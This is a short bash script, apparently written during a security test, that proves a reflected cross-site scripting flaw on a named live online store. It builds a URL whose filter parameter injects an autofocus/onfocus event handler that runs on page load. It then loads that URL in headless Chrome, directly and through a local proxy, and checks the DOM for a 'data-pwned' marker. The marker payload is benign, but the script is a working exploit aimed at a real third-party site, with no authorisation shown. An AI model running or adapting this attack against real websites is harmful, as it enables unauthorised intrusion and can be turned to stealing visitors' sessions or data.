#!/bin/bash
# Prove the injected handler actually runs, in a real browser, against the live host.
# The payload uses autofocus+onfocus, so it fires on load with no user interaction.
# It writes a DOM attribute instead of opening a dialog so the result is checkable.
URL='https://wondertech.ua/katalog/manufacturers/cooyee?extra_fields_sl[export_84][max]=11/2011"autofocus onfocus=document.body.dataset.pwned=1 x="'

run() {
  label="$1"; shift
  out="/root/wt_dom_${label}.html"
  err="/tmp/chrome_${label}.err"
  rm -rf "/tmp/chrome_${label}"
  timeout 120 google-chrome --headless=new --no-sandbox --disable-gpu \
    --disable-dev-shm-usage --no-first-run --no-default-browser-check \
    --user-data-dir="/tmp/chrome_${label}" --virtual-time-budget=12000 \
    "$@" --dump-dom "$URL" > "$out" 2>"$err"
  rc=$?
  echo "=== ${label}: exit=$rc dom=$(stat -c%s "$out" 2>/dev/null) bytes"
  echo -n "    injected input present: "
  grep -c 'ch_slider_to_export_84' "$out" 2>/dev/null || echo 0
  echo -n "    data-pwned in DOM      : "
  grep -o 'data-pwned="[^"]*"' "$out" 2>/dev/null | head -2 || echo "absent"
  if [ "$(stat -c%s "$out" 2>/dev/null || echo 0)" -lt 2000 ]; then
    echo "    chrome stderr: $(tail -3 "$err" 2>/dev/null | tr '\n' ' ' | cut -c1-200)"
  fi
}

run direct
run proxied --proxy-server=http://127.0.0.1:9059
